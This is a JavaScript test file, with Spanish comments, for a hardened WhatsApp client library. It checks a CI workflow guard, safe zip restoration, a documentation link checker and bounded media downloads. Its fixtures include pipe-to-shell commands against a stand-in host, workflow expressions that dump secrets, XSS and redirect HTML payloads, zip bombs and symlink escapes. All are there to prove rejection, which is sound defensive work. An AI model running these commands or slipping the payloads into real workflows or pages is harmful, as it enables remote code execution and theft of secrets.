'use strict';
// Tests del autor, ronda 2 (2026-12-15): los 10 defectos acreditados por
// el re-automator distinto de las 09:37. Escritos antes del fix.
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const test = require('node:test');
const zlib = require('node:zlib');
const guard = require('./ci-guard');
const docs = require('./docs');
const Util = require('../../src/util/Util');
const RemoteAuth = require('../../src/authStrategies/RemoteAuth');
const MessageMedia = require('../../src/structures/MessageMedia');
const RemoteWebCache = require('../../src/webCache/RemoteWebCache');

const tmp = (p = 'r2-') => fs.mkdtempSync(path.join(os.tmpdir(), p));
const read = (p) => fs.readFileSync(p, 'utf8');

function copiaRepo() {
    const d = tmp('r2-guard-');
    fs.cpSync('.github', path.join(d, '.github'), { recursive: true });
    // Ronda 3: la copia lleva el gobierno completo que la guarda exige.
    for (const f of [
        'package.json',
        'package-lock.json',
        'eslint.config.mjs',
        '.prettierrc.json',
        '.prettierignore',
        '.editorconfig',
        '.jsdoc.json',
        '.gitignore',
        '.gitattributes',
        '.npmignore',
        '.lintstagedrc.json',
        'commitlint.config.js',
        '.husky/pre-commit',
        '.husky/commit-msg',
    ]) {
        fs.mkdirSync(path.dirname(path.join(d, f)), {
            recursive: true,
        });
        fs.copyFileSync(f, path.join(d, f));
    }
    return d;
}
function erroresMain(d) {
    const before = process.exitCode;
    const e = guard.main(d);
    process.exitCode = before;
    return e;
}

test('guarda: inventario cerrado, no controlados fijados y scripts exactos', () => {
    assert.deepEqual(erroresMain(copiaRepo()), []);
    // Workflow nuevo sin uses, con write y run libre.
    let d = copiaRepo();
    fs.writeFileSync(
        path.join(d, '.github/workflows/evil.yml'),
        'name: E\non: {pull_request_target: null}\n' +
            'permissions: {contents: write}\njobs:\n  x:\n' +
            '    runs-on: ubuntu-latest\n    steps:\n' +
            '      - run: curl https://x.invalid/s | sh\n',
    );
    assert.match(erroresMain(d).join('\n'), /evil\.yml/);
    // Fichero extra aunque no sea YAML, y workflow que falta.
    d = copiaRepo();
    fs.writeFileSync(path.join(d, '.github/workflows/notas.txt'), 'x');
    assert.ok(erroresMain(d).length);
    d = copiaRepo();
    fs.rmSync(path.join(d, '.github/workflows/stale.yml'));
    assert.match(erroresMain(d).join('\n'), /stale\.yml/);
    // No controlado modificado: el hash fijado lo caza.
    d = copiaRepo();
    const f = path.join(d, '.github/workflows/update.yml');
    fs.writeFileSync(f, read(f).replace('wwebjs', 'otro'));
    assert.match(erroresMain(d).join('\n'), /update\.yml/);
    // Symlink en vez de workflow.
    d = copiaRepo();
    fs.rmSync(path.join(d, '.github/workflows/stale.yml'));
    fs.symlinkSync(
        '/etc/hostname',
        path.join(d, '.github/workflows/stale.yml'),
    );
    assert.ok(erroresMain(d).length);
    // Scripts falsificados, extra, ausente y package.json roto/ausente.
    for (const muta of [
        (p) => {
            for (const k of [
                'lint',
                'test:rhodiz',
                'coverage',
                'docs:check',
                'format:check',
                'test:ci-guard',
                'types:check',
                'ci:guard',
            ])
                p.scripts[k] = 'true';
        },
        (p) => (p.scripts.extra = 'curl x | sh'),
        (p) => delete p.scripts.lint,
        (p) => (p.scripts.prepare = 'curl x | sh'),
    ]) {
        d = copiaRepo();
        const p = JSON.parse(read('package.json'));
        muta(p);
        fs.writeFileSync(path.join(d, 'package.json'), JSON.stringify(p));
        assert.match(erroresMain(d).join('\n'), /package\.json|script/i);
    }
    d = copiaRepo();
    fs.writeFileSync(path.join(d, 'package.json'), 'no json');
    assert.ok(erroresMain(d).length);
    d = copiaRepo();
    fs.rmSync(path.join(d, 'package.json'));
    assert.ok(erroresMain(d).length);
});

test('guarda: disparadores exactos, secretos en todo campo, ciclo y orden', () => {
    const lint = () => read('.github/workflows/lint.yml');
    const chk = (n, t) => guard.checkWorkflow(`.github/workflows/${n}`, t);
    for (const n of ['lint.yml', 'tests.yml', 'rhodiz-ci-e2e.yml']) {
        const s = read(`.github/workflows/${n}`);
        assert.match(s, /push:\n\s+branches: \[main\]/, n);
        assert.match(s, /pull_request:\n\s+branches: \[main\]/, n);
        assert.deepEqual(chk(n, s), [], n);
        assert.ok(
            chk(n, s.replace('branches: [main]', 'branches: [nunca]')).length,
        );
        assert.ok(
            chk(n, s.replace(/ {4}push:\n {8}branches: \[main\]\n/, '')).length,
        );
        assert.ok(
            chk(n, s.replace('branches: [main]', 'branches: [main, otra]'))
                .length,
        );
    }
    // Secretos y expresiones fuera de la unica concurrency admitida.
    const tests = read('.github/workflows/tests.yml');
    for (const [n, s] of [
        [
            'tests.yml',
            tests.replace(
                /\$\{\{ github\.workflow \}\}.*$/m,
                '${{ toJSON(secrets) }}',
            ),
        ],
        [
            'lint.yml',
            lint().replace('name: Lint', 'name: ${{ toJSON(secrets) }}'),
        ],
        ['lint.yml', lint().replace('name: ESLint', 'name: ${{ secrets.X }}')],
        ['lint.yml', lint().replace('Run ESLint', '${{ github.token }}')],
        ['lint.yml', lint().replace('name: Lint', 'name: secrets')],
        ['lint.yml', lint().replace('name: Lint', 'name: ${{ github.sha }}')],
    ]) {
        assert.ok(chk(n, s).length, s.slice(0, 80));
    }
    // Ancla ciclica: errores controlados, no RangeError.
    const d = tmp('r2-ciclo-');
    fs.mkdirSync(path.join(d, '.github/workflows'), { recursive: true });
    fs.writeFileSync(
        path.join(d, '.github/workflows/c.yml'),
        'name: x\njobs: &a\n  x: *a\n',
    );
    let r;
    assert.doesNotThrow(() => (r = guard.checkAllActions(d)));
    assert.match(r.join('\n'), /cicl/i);
    assert.match(
        chk('lint.yml', 'name: x\njobs: &a\n  x: *a\n').join('\n'),
        /cicl/i,
    );
    // La guarda corre directa y antes de cualquier npm run.
    assert.ok(
        chk(
            'lint.yml',
            lint().replace('npm ci --ignore-scripts', 'npm run lint'),
        ).length,
    );
    assert.match(lint(), /node tools\/rhodiz\/ci-guard\.js/);
});

test('tipos: LaunchOptions, @types/node declarado y puerta tsc', () => {
    const dts = read('index.d.ts');
    assert.doesNotMatch(dts, /PuppeteerNodeLaunchOptions/);
    assert.match(dts, /puppeteer\.LaunchOptions/);
    assert.match(dts, /size\?: number/);
    const p = JSON.parse(read('package.json'));
    assert.match(p.dependencies['@types/node'], /^22\./);
    assert.ok(p.devDependencies.typescript);
    assert.ok(p.devDependencies.parse5);
    assert.match(p.scripts['types:check'], /\btsc\b.*index\.d\.ts/);
    assert.match(read('.github/workflows/lint.yml'), /types:check/);
    assert.match(p.scripts.coverage, /--per-file/);
    assert.match(read('tools/rhodiz/LEDGER.md'), /e2e-consumer/);
});

// --- RemoteAuth ---
const CRC = (() => {
    const t = [];
    for (let n = 0; n < 256; n++) {
        let c = n;
        for (let k = 0; k < 8; k++)
            c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
        t[n] = c >>> 0;
    }
    return (b) => {
        let c = 0xffffffff;
        for (const x of b) c = t[(c ^ x) & 255] ^ (c >>> 8);
        return (c ^ 0xffffffff) >>> 0;
    };
})();
function zipManual(entries) {
    const locales = [];
    const centrales = [];
    let off = 0;
    for (const e of entries) {
        const nombre = Buffer.from(e.nombre);
        const datos = e.datos || Buffer.alloc(0);
        const comp = e.deflate
            ? zlib.deflateRawSync(datos)
            : e.comprimido || datos;
        const metodo = e.deflate || e.comprimido ? 8 : 0;
        const crc = e.crc === undefined ? CRC(datos) : e.crc;
        const modo = e.modo === undefined ? 0o100600 : e.modo;
        const tam = e.tam === undefined ? datos.length : e.tam;
        const l = Buffer.alloc(30);
        l.writeUInt32LE(0x04034b50, 0);
        l.writeUInt16LE(20, 4);
        l.writeUInt16LE(0x800, 6);
        l.writeUInt16LE(metodo, 8);
        l.writeUInt32LE(crc, 14);
        l.writeUInt32LE(comp.length, 18);
        l.writeUInt32LE(tam, 22);
        l.writeUInt16LE(nombre.length, 26);
        locales.push(l, nombre, comp);
        const c = Buffer.alloc(46);
        c.writeUInt32LE(0x02014b50, 0);
        c.writeUInt16LE(0x031e, 4);
        c.writeUInt16LE(20, 6);
        c.writeUInt16LE(0x800, 8);
        c.writeUInt16LE(metodo, 10);
        c.writeUInt32LE(crc, 16);
        c.writeUInt32LE(e.compTam || comp.length, 20);
        c.writeUInt32LE(tam, 24);
        c.writeUInt16LE(nombre.length, 28);
        c.writeUInt32LE((modo << 16) >>> 0, 38);
        c.writeUInt32LE(off, 42);
        centrales.push(c, nombre);
        off += 30 + nombre.length + comp.length;
    }
    const cen = Buffer.concat(centrales);
    const fin = Buffer.alloc(22);
    fin.writeUInt32LE(0x06054b50, 0);
    fin.writeUInt16LE(Math.min(entries.length, 0xffff), 8);
    fin.writeUInt16LE(Math.min(entries.length, 0xffff), 10);
    fin.writeUInt32LE(cen.length, 12);
    fin.writeUInt32LE(off, 16);
    return Buffer.concat([...locales, cen, fin]);
}
function ra() {
    const d = tmp('r2-ra-');
    const a = new RemoteAuth({
        store: {},
        backupSyncIntervalMs: 60000,
        dataPath: path.join(d, 'data'),
        clientId: 'x',
    });
    a.userDataDir = path.join(d, 'data', 'RemoteAuth-x');
    a.sessionName = 'RemoteAuth-x';
    fs.mkdirSync(path.join(d, 'data'), { recursive: true });
    return [a, d];
}
async function extraer(a, buf) {
    const z = path.join(a.dataPath, 's.zip');
    fs.writeFileSync(z, buf);
    await a.unCompressSession(z);
}
function sesion(a) {
    const base = path.join(a.userDataDir, 'Default');
    fs.mkdirSync(path.join(base, 'IndexedDB'), { recursive: true });
    fs.mkdirSync(path.join(base, 'Local Storage'), { recursive: true });
    fs.writeFileSync(path.join(base, 'IndexedDB/ok'), 'ok');
    return base;
}
function staged(a) {
    let o = '';
    const w = (d) => {
        for (const e of fs.readdirSync(d, { withFileTypes: true })) {
            const f = path.join(d, e.name);
            if (e.isDirectory()) w(f);
            else if (e.isFile()) o += fs.readFileSync(f, 'utf8');
        }
    };
    if (fs.existsSync(a.tempDir)) w(a.tempDir);
    return o;
}

test('RemoteAuth: raiz, padre, hardlink y destino del zip', async () => {
    let [a, d] = ra();
    let fuera = path.join(d, 'fuera');
    fs.mkdirSync(fuera);
    fs.symlinkSync(fuera, a.userDataDir);
    await assert.rejects(
        extraer(
            a,
            zipManual([{ nombre: 'Default/x', datos: Buffer.from('f') }]),
        ),
        /symlink/i,
    );
    assert.equal(fs.existsSync(path.join(fuera, 'Default/x')), false);
    await assert.rejects(a.compressSession(), /symlink/i);
    // Padre de dataPath symlink.
    const d2 = tmp('r2-ra-');
    fs.mkdirSync(path.join(d2, 'real'));
    fs.symlinkSync(path.join(d2, 'real'), path.join(d2, 'link'));
    const b = new RemoteAuth({
        store: {},
        backupSyncIntervalMs: 60000,
        dataPath: path.join(d2, 'link', 'data'),
        clientId: 'x',
    });
    b.userDataDir = path.join(d2, 'link', 'data', 'RemoteAuth-x');
    b.sessionName = 'RemoteAuth-x';
    await assert.rejects(b.compressSession(), /symlink/i);
    // Default symlink: nada de fuera entra.
    [a, d] = ra();
    fuera = path.join(d, 'fuera');
    fs.mkdirSync(path.join(fuera, 'IndexedDB'), { recursive: true });
    fs.writeFileSync(path.join(fuera, 'IndexedDB/x'), 'SECRETO-PADRE');
    fs.mkdirSync(a.userDataDir, { recursive: true });
    fs.symlinkSync(fuera, path.join(a.userDataDir, 'Default'));
    // Ronda 4: sin nada real que copiar, el backup rechaza en vez de
    // guardar un zip vacio; lo de fuera sigue sin entrar.
    await assert.rejects(a.compressSession(), /no content/i);
    assert.ok(!staged(a).includes('SECRETO-PADRE'));
    // Hardlink a fuera.
    [a, d] = ra();
    const base = sesion(a);
    fs.writeFileSync(path.join(d, 'secreto'), 'SECRETO-HARD');
    fs.linkSync(path.join(d, 'secreto'), path.join(base, 'IndexedDB/hard'));
    await a.compressSession();
    assert.ok(!staged(a).includes('SECRETO-HARD'));
    // Zip preexistente 0644 queda 0600; destino symlink rechazado.
    [a, d] = ra();
    sesion(a);
    const z = path.join(a.dataPath, 'RemoteAuth-x.zip');
    fs.writeFileSync(z, 'viejo');
    fs.chmodSync(z, 0o644);
    await a.compressSession();
    assert.equal(fs.statSync(z).mode & 0o777, 0o600);
    [a, d] = ra();
    sesion(a);
    fs.writeFileSync(path.join(d, 'victima'), 'INTACTO');
    fs.symlinkSync(
        path.join(d, 'victima'),
        path.join(a.dataPath, 'RemoteAuth-x.zip'),
    );
    await assert.rejects(a.compressSession(), /symlink/i);
    assert.equal(fs.readFileSync(path.join(d, 'victima'), 'utf8'), 'INTACTO');
    // Zip de entrada symlink fuera; tempDir ya no se usa (ronda 3).
    [a, d] = ra();
    const real = path.join(d, 'real.zip');
    fs.writeFileSync(
        real,
        zipManual([{ nombre: 'Default/x', datos: Buffer.from('x') }]),
    );
    fs.symlinkSync(real, path.join(a.dataPath, 's.zip'));
    await assert.rejects(
        a.unCompressSession(path.join(a.dataPath, 's.zip')),
        /symlink/i,
    );
    [a, d] = ra();
    sesion(a);
    fs.mkdirSync(path.join(d, 'otro'));
    fs.writeFileSync(path.join(d, 'otro', 'victima'), 'INTACTO');
    fs.symlinkSync(path.join(d, 'otro'), a.tempDir);
    await a.compressSession();
    assert.equal(
        fs.readFileSync(path.join(d, 'otro', 'victima'), 'utf8'),
        'INTACTO',
    );
});

test('RemoteAuth: CRC, duplicados, topes, atomico y 0700', async () => {
    let [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                { nombre: 'Default/x', datos: Buffer.from('hola'), crc: 12345 },
            ]),
        ),
        /CRC/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                { nombre: 'Default/x', datos: Buffer.from('uno') },
                { nombre: 'Default/x', datos: Buffer.from('dos') },
            ]),
        ),
        /duplicate/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                { nombre: 'Default/', modo: 0o040700 },
                { nombre: 'Default/', modo: 0o040700 },
            ]),
        ),
        /duplicate/,
    );
    // Bomba por ratio, fichero declarado enorme, total y entradas.
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                {
                    nombre: 'Default/big',
                    datos: Buffer.alloc(16 * 1024 * 1024),
                    deflate: true,
                },
            ]),
        ),
        /ratio/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                {
                    nombre: 'Default/big',
                    datos: Buffer.from('x'),
                    tam: 300 * 1024 * 1024,
                },
            ]),
        ),
        /size limit/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual(
                [0, 1, 2].map((i) => ({
                    nombre: `Default/f${i}`,
                    datos: Buffer.from('x'),
                    tam: 200 * 1024 * 1024,
                    compTam: 4 * 1024 * 1024,
                })),
            ),
        ),
        /total size limit/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual(
                Array.from({ length: 10001 }, (x, i) => ({
                    nombre: `Default/f${i}`,
                    datos: Buffer.alloc(0),
                })),
            ),
        ),
        /entries/,
    );
    // Tamano real distinto del declarado.
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                { nombre: 'Default/x', datos: Buffer.from('hola'), tam: 2 },
            ]),
        ),
        /size mismatch/,
    );
    [a] = ra();
    await assert.rejects(
        extraer(
            a,
            zipManual([
                {
                    nombre: 'Default/bomba',
                    datos: Buffer.alloc(8 * 1024 * 1024),
                    deflate: true,
                    tam: 1024,
                },
            ]),
        ),
        /size mismatch/,
    );
    // Corrupto a mitad: ni parcial ni tocar la sesion anterior.
    [a] = ra();
    fs.mkdirSync(path.join(a.userDataDir, 'Default'), { recursive: true });
    fs.writeFileSync(path.join(a.userDataDir, 'Default/antes'), 'antes');
    await assert.rejects(
        extraer(
            a,
            zipManual([
                { nombre: 'Default/uno', datos: Buffer.from('uno') },
                {
                    nombre: 'Default/dos',
                    datos: Buffer.from('x'.repeat(100)),
                    comprimido: Buffer.from('deflate-roto!!'),
                },
            ]),
        ),
    );
    assert.equal(
        fs.readFileSync(path.join(a.userDataDir, 'Default/antes'), 'utf8'),
        'antes',
    );
    assert.equal(fs.existsSync(path.join(a.userDataDir, 'Default/uno')), false);
    assert.deepEqual(
        fs.readdirSync(a.dataPath).filter((n) => n.includes('rhodiz-extract')),
        [],
    );
    // Directorios preexistentes 0755 quedan 0700 tras restaurar.
    [a] = ra();
    fs.mkdirSync(path.join(a.userDataDir, 'Default'), {
        recursive: true,
        mode: 0o755,
    });
    fs.chmodSync(a.userDataDir, 0o755);
    fs.chmodSync(path.join(a.userDataDir, 'Default'), 0o755);
    await extraer(
        a,
        zipManual([{ nombre: 'Default/x', datos: Buffer.from('x') }]),
    );
    assert.equal(fs.statSync(a.userDataDir).mode & 0o777, 0o700);
    assert.equal(
        fs.statSync(path.join(a.userDataDir, 'Default')).mode & 0o777,
        0o700,
    );
    assert.ok(RemoteAuth.LIMITS && RemoteAuth.LIMITS.maxEntries === 10000);
});

test('RemoteAuth: constructor y restauracion por store', async () => {
    assert.throws(
        () =>
            new RemoteAuth({
                store: {},
                backupSyncIntervalMs: 60000,
                clientId: 'mal id!',
            }),
        /clientId/,
    );
    assert.throws(
        () => new RemoteAuth({ store: {}, backupSyncIntervalMs: 1 }),
        /60000/,
    );
    assert.throws(
        () => new RemoteAuth({ backupSyncIntervalMs: 60000 }),
        /store/,
    );
    assert.throws(() => new RemoteAuth(), /60000/);
    const d = tmp('r2-store-');
    const zip = zipManual([{ nombre: 'Default/x', datos: Buffer.from('x') }]);
    const store = {
        sessionExists: async () => true,
        extract: async ({ path: p }) => fs.writeFileSync(p, zip),
        delete: async () => {},
        save: async () => {},
    };
    const a = new RemoteAuth({
        store,
        backupSyncIntervalMs: 60000,
        dataPath: d,
    });
    a.client = { options: { puppeteer: {} }, emit: () => {} };
    await a.beforeBrowserInitialized();
    assert.equal(
        fs.readFileSync(path.join(a.userDataDir, 'Default/x'), 'utf8'),
        'x',
    );
    store.sessionExists = async () => false;
    await a.deleteRemoteSession();
    await a.disconnect();
});

// --- Docs ---
function arbolDocs(index) {
    const d = tmp('r2-docs-');
    fs.mkdirSync(path.join(d, 'styles'));
    fs.writeFileSync(path.join(d, 'styles/jsdoc-default.css'), 'a{color:#000}');
    for (let i = 0; i < 75; i++)
        fs.writeFileSync(path.join(d, `p${i}.html`), '<h1 id="x">p</h1>');
    fs.writeFileSync(path.join(d, 'global.html'), '<h1>g</h1>');
    fs.writeFileSync(path.join(d, 'Client.html'), '<h1>c</h1>');
    fs.writeFileSync(path.join(d, 'index.html'), index);
    return d;
}

test('docs: parser real, construcciones peligrosas y CNAME exacto', () => {
    const malos = [
        '<a href="javascript:alert(1)" href="p1.html">x</a>',
        '<base href="https://evil.invalid/"><a href="p1.html">x</a>',
        '<base><a href="p1.html">x</a>',
        '<meta http-equiv="refresh" content="0;url=https://evil.invalid/">',
        '<meta http-equiv="ReFrEsH" content="0">',
        '<link rel="preload" as="image" imagesrcset="../fuera.png 1x">',
        '<a href="p1.html" ping="https://evil.invalid/t">x</a>',
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
        '<style>a{background:image-set("../fuera.png" 1x)}</style>',
        '<style>a{background:-webkit-image-set(url(../fuera.png) 1x)}</style>',
        '<style>a{background:u\\72l(../fuera.png)}</style>',
        '<style>@\\69mport "../fuera.css";</style>',
        '<a/href="javascript:alert(1)">x</a>',
        '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
        '<form><button formaction="javascript:alert(1)">x</button></form>',
        '<object data="../fuera.bin"></object>',
        '<video><track src="../fuera.vtt"></video>',
        '<a href="p1.html" style="background:image-set(\'../f.png\' 1x)">x</a>',
        '<template><a href="javascript:alert(1)">x</a></template>',
        '<a href="p1.html" onclick="alert(1)">x</a>',
        '<img src="p1.html" onerror="alert(1)">',
    ];
    for (const html of malos) {
        assert.ok(docs.checkTree(arbolDocs(html)).length, html);
    }
    assert.doesNotThrow(() =>
        docs.refsOf('index.html', '<a href="&#x110000;.html">x</a>'),
    );
    assert.doesNotThrow(() =>
        docs.refsOf('a.css', 'a{background:url(\\110000 x.png)}'),
    );
    // Duplicado: manda el primero, como en el navegador.
    assert.deepEqual(
        docs.refsOf('a.html', '<a href="p1.html" href="javascript:x">y</a>'),
        ['p1.html'],
    );
    // Comentarios, script y textarea no son referencias.
    assert.deepEqual(
        docs.refsOf(
            'a.html',
            '<!-- <a href="no.html"> --><script>var x="<a href=no2.html>";</script>' +
                '<textarea><a href="no3.html"></textarea><a href="si.html">x</a>',
        ),
        ['si.html'],
    );
    assert.ok(
        docs.refsOf('a.css', 'x{background:url(\\62 .css)}').includes('b.css'),
    );
    // CNAME: exacto o rojo, en compare y en arbol.
    const g = tmp('r2-cname-');
    const c = tmp('r2-cname-');
    fs.writeFileSync(path.join(g, 'index.html'), 'x');
    fs.writeFileSync(path.join(c, 'index.html'), 'x');
    assert.match(docs.compareTrees(g, c).join('\n'), /CNAME/);
    fs.writeFileSync(path.join(c, 'CNAME'), 'evil.invalid\n');
    assert.match(docs.compareTrees(g, c).join('\n'), /CNAME/);
    fs.writeFileSync(path.join(c, 'CNAME'), 'docs.wwebjs.dev');
    assert.deepEqual(docs.compareTrees(g, c), []);
    const d = arbolDocs('<h1>i</h1>');
    fs.writeFileSync(path.join(d, 'CNAME'), 'evil.invalid');
    assert.match(docs.checkTree(d).join('\n'), /CNAME/);
});

// --- fetch / Util ---
async function servidor(fn) {
    const s = http.createServer(fn);
    await new Promise((r) => s.listen(0, '127.0.0.1', r));
    return [s, `http://127.0.0.1:${s.address().port}`];
}

test('fetch: size en streaming, no-2xx, deadline y variantes', async () => {
    const [s, b] = await servidor((q, r) => {
        if (q.url === '/grande.png') {
            r.writeHead(200, { 'content-type': 'image/png' });
            r.write('x'.repeat(50000));
            return r.end('y'.repeat(50000));
        }
        if (q.url === '/lento.png' || q.url === '/v/lento') {
            return setTimeout(() => r.end('tarde'), 1500);
        }
        if (q.url === '/goteo.png') {
            r.writeHead(200, { 'content-type': 'image/png' });
            r.write('x');
            return setTimeout(() => r.end('y'), 1500);
        }
        if (q.url === '/vacio.png') {
            r.writeHead(204);
            return r.end();
        }
        if (q.url === '/nombre') {
            r.writeHead(200, {
                'content-type': 'image/png',
                'content-disposition': 'attachment; filename="foto.png"',
            });
            return r.end('hola');
        }
        if (q.url === '/') return r.end('raiz');
        if (q.url.startsWith('/v/')) return r.end('VER');
        r.writeHead(q.url === '/500.png' ? 500 : 404, {
            'content-type': 'image/png',
        });
        return r.end('no');
    });
    try {
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/grande.png`, {
                reqOptions: { size: 1024 },
            }),
            /size|limite|excede/i,
        );
        assert.equal(
            Buffer.from(
                (
                    await MessageMedia.fromUrl(`${b}/grande.png`, {
                        reqOptions: { size: 200000 },
                    })
                ).data,
                'base64',
            ).length,
            100000,
        );
        await assert.rejects(MessageMedia.fromUrl(`${b}/no.png`), /404/);
        await assert.rejects(MessageMedia.fromUrl(`${b}/500.png`), /500/);
        const t0 = Date.now();
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/lento.png`, {
                reqOptions: { timeoutMs: 100 },
            }),
        );
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/goteo.png`, {
                reqOptions: { timeoutMs: 100 },
            }),
        );
        assert.ok(Date.now() - t0 < 1400, 'deadline real');
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/grande.png`, {
                reqOptions: { size: -1 },
            }),
            TypeError,
        );
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/grande.png`, {
                reqOptions: { timeoutMs: 0 },
            }),
            TypeError,
        );
        // Overflow acotado y signal del llamador; 204 vacio ya no es
        // media (ronda 3).
        assert.equal(
            (
                await MessageMedia.fromUrl(`${b}/grande.png`, {
                    reqOptions: { timeoutMs: 2 ** 31, size: 200000 },
                })
            ).filesize,
            100000,
        );
        await assert.rejects(MessageMedia.fromUrl(`${b}/vacio.png`));
        const ctl = new AbortController();
        ctl.abort();
        await assert.rejects(
            MessageMedia.fromUrl(`${b}/grande.png`, {
                reqOptions: { signal: ctl.signal },
            }),
        );
        // unsafeMime + content-disposition, filename propio y cliente.
        const m = await MessageMedia.fromUrl(`${b}/nombre`, {
            unsafeMime: true,
        });
        assert.equal(m.filename, 'foto.png');
        assert.equal(m.mimetype, 'image/png');
        assert.equal(m.filesize, 4); // bytes reales, ronda 3
        assert.equal(
            (
                await MessageMedia.fromUrl(`${b}/nombre`, {
                    unsafeMime: true,
                    filename: 'mio.png',
                })
            ).filename,
            'mio.png',
        );
        const client = { pupPage: { evaluate: (fn, url, o) => fn(url, o) } };
        assert.equal(
            Buffer.from(
                (
                    await MessageMedia.fromUrl(`${b}/nombre`, {
                        unsafeMime: true,
                        client,
                    })
                ).data,
                'base64',
            ).toString(),
            'hola',
        );
        assert.equal(
            (await MessageMedia.fromUrl(`${b}/`, { unsafeMime: true }))
                .filename,
            'file',
        );
        // RemoteWebCache con deadline propio.
        const errores = [];
        const original = console.error;
        console.error = (...x) => errores.push(x.join(' '));
        try {
            assert.equal(
                await new RemoteWebCache({
                    remotePath: `${b}/v/{version}`,
                    timeoutMs: 100,
                }).resolve('lento'),
                null,
            );
            await assert.rejects(
                new RemoteWebCache({
                    remotePath: `${b}/v/{version}`,
                    strict: true,
                    timeoutMs: 100,
                }).resolve('lento'),
                /Couldn't load/,
            );
        } finally {
            console.error = original;
        }
        assert.ok(errores.length);
        assert.throws(
            () => new RemoteWebCache({ remotePath: b, timeoutMs: 0 }),
            TypeError,
        );
        assert.equal(
            await new RemoteWebCache({
                remotePath: `${b}/v/{version}`,
                timeoutMs: 2 ** 31,
            }).resolve('ok'),
            'VER',
        );
    } finally {
        s.closeAllConnections();
        s.close();
    }
});

function fakeFfmpeg(salida) {
    const d = tmp('r2-ff-');
    const bin = path.join(d, 'ffmpeg');
    fs.writeFileSync(
        bin,
        '#!' +
            process.execPath +
            '\n' +
            "const fs=require('fs');process.stdin.resume();" +
            "process.stdin.on('end',()=>fs.writeFileSync(" +
            'process.argv[process.argv.length-1],Buffer.from(' +
            JSON.stringify(salida) +
            ",'latin1')));\n",
    );
    fs.chmodSync(bin, 0o755);
    Util.setFfmpegPath(bin);
    return d;
}
const VID = {
    mimetype: 'video/mp4',
    data: Buffer.from('v').toString('base64'),
    filename: 'v.mp4',
};

test('Util: overflow acotado, dispatcher exacto y magic webp', async () => {
    let d = fakeFfmpeg(
        Buffer.from(
            'UklGRiIAAABXRUJQVlA4IBYAAAAwAQCdASoBAAEADsD+JaQAA3AAAAAA',
            'base64',
        ).toString('latin1'),
    );
    try {
        const warnings = [];
        const h = (w) => warnings.push(w.name);
        process.on('warning', h);
        try {
            const r = await Util.formatVideoToWebpSticker(VID, {
                timeoutMs: 2 ** 31,
            });
            assert.equal(r.mimetype, 'image/webp');
            await Util.formatVideoToWebpSticker(VID, { timeoutMs: 1e15 });
        } finally {
            process.off('warning', h);
        }
        assert.deepEqual(warnings, []);
        await assert.rejects(
            Util.formatVideoToWebpSticker(VID, { timeoutMs: Infinity }),
            TypeError,
        );
        await assert.rejects(
            Util.formatVideoToWebpSticker(VID, { timeoutMs: -1 }),
            TypeError,
        );
    } finally {
        Util.setFfmpegPath('ffmpeg');
        fs.rmSync(d, { recursive: true, force: true });
    }
    for (const salida of ['NOTWEBP', 'RIFFxxxxNOPE', 'RIFF', 'RIFXxxxxWEBP']) {
        d = fakeFfmpeg(salida);
        try {
            await assert.rejects(
                Util.formatVideoToWebpSticker(VID),
                /webp/i,
                salida,
            );
        } finally {
            Util.setFfmpegPath('ffmpeg');
            fs.rmSync(d, { recursive: true, force: true });
        }
    }
    for (const m of [
        'text/image-webp',
        'text/video',
        'image',
        'image/',
        'x-image/png',
        'image/png/extra',
        'video/mp4/extra',
        undefined,
        42,
    ]) {
        await assert.rejects(
            Util.formatToWebpSticker({ mimetype: m, data: 'eA==' }, {}, null),
            /Invalid|not a/,
            String(m),
        );
    }
    await assert.rejects(
        Util.formatImageToWebpSticker({
            mimetype: 'text/image-webp',
            data: 'eA==',
        }),
        /not a image/,
    );
    await assert.rejects(
        Util.formatImageToWebpSticker({ mimetype: 'image/webp', data: 'eA==' }),
        /webp/i,
    );
    // image/webp con parametros y magic real pasa tal cual.
    const webp = {
        mimetype: 'image/webp; x=1',
        data: 'UklGRiIAAABXRUJQVlA4IBYAAAAwAQCdASoBAAEADsD+JaQAA3AAAAAA',
    };
    // Ronda 4: normalizado a image/webp pelado, no tal cual.
    const normalizado = await Util.formatImageToWebpSticker(webp);
    assert.equal(normalizado.data, webp.data);
    assert.equal(normalizado.mimetype, 'image/webp');
});

test('Client.initialize ejecuta loadPuppeteer sin sesion real', async () => {
    const { Client } = require('../../index');
    const c = new Client({
        puppeteer: { executablePath: '/no/existe/chrome-rhodiz' },
        userAgent: false,
    });
    await assert.rejects(c.initialize());
});

test('OpenSpec al dia sin estado stale', () => {
    const tasks = read('openspec/changes/whatsapp-panel-1-4/tasks.md');
    assert.doesNotMatch(tasks, /CI cero warnings no acreditada/);
    assert.doesNotMatch(tasks, /ffmpeg real no acreditada/);
    assert.doesNotMatch(
        tasks,
        /cobertura reproducible desde script guardado \(tools\/rhodiz,/,
    );
    assert.match(tasks, /2\.10/);
    // F1: las casillas 3.1/3.2/3.3 no se fijan aqui a un dia concreto;
    // correccion-f1.test.js las cruza con el estado vigente de proposal.
    assert.match(tasks, /- \[.\] 3\.1/);
    const spec = read(
        'openspec/changes/whatsapp-panel-1-4/specs/ci-dependencias-docs/spec.md',
    );
    assert.equal((spec.match(/### Requirement:/g) || []).length, 7);
    assert.match(spec, /inventario cerrado/i);
    assert.match(spec, /CNAME/);
    assert.match(spec, /CRC/);
});
